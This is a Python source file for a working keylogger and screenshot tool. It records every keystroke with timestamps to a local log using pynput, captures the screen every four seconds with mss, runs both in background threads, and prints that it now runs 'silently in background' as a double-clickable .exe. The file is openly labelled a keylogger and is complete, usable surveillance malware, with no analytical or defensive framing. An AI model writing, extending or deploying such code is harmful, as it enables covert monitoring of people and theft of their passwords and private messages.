import os
import time
import threading
import sys
from datetime import datetime

LOCK_FILE = "kl.lock"   

def is_running():
    return os.path.exists(LOCK_FILE)

def create_lock():
    with open(LOCK_FILE, "w") as f:
        f.write(str(os.getpid()))

def remove_lock():
    if os.path.exists(LOCK_FILE):
        try:
            os.remove(LOCK_FILE)
        except:
            pass

if is_running():
    print("[+] Another instance detected → stopping the keylogger now...")
    remove_lock()
    time.sleep(1)
    sys.exit(0)
else:
    create_lock()
    print("[+] Starting keylogger + screenshot tool...")

from pynput import keyboard

log_file = "keystrokes.log"

def on_press(key):
    try:
        with open(log_file, "a", encoding="utf-8") as f:
            f.write(f"{datetime.now().strftime('%Y-%m-%d %H:%M:%S')} | {key.char}\n")
    except AttributeError:
        with open(log_file, "a", encoding="utf-8") as f:
            f.write(f"{datetime.now().strftime('%Y-%m-%d %H:%M:%S')} | [{key}]\n")

def start_keylogger():
    with keyboard.Listener(on_press=on_press) as listener:
        listener.join()

from mss import mss
from PIL import Image

screenshot_folder = "screenshots"

def take_screenshot():
    if not os.path.exists(screenshot_folder):
        os.makedirs(screenshot_folder)
    try:
        with mss() as sct:
            monitor = sct.monitors[1]         
            screenshot = sct.grab(monitor)
            img = Image.frombytes("RGB", screenshot.size, screenshot.bgra, "raw", "BGRX")
            filename = f"screenshot_{datetime.now().strftime('%Y%m%d_%H%M%S')}.png"
            img.save(os.path.join(screenshot_folder, filename))
    except:
        pass   

def screenshot_timer():
    while is_running():          
        take_screenshot()
        time.sleep(4)

if __name__ == "__main__":
    key_thread = threading.Thread(target=start_keylogger, daemon=True)
    key_thread.start()
    
    screen_thread = threading.Thread(target=screenshot_timer, daemon=True)
    screen_thread.start()
    
    print("[+] Now running silently in background.\nDouble-click this .exe again anytime to stop it cleanly.")
    
    try:
        while is_running():
            time.sleep(2)
    finally:
        remove_lock()
        print("[+] Keylogger stopped. All data saved.")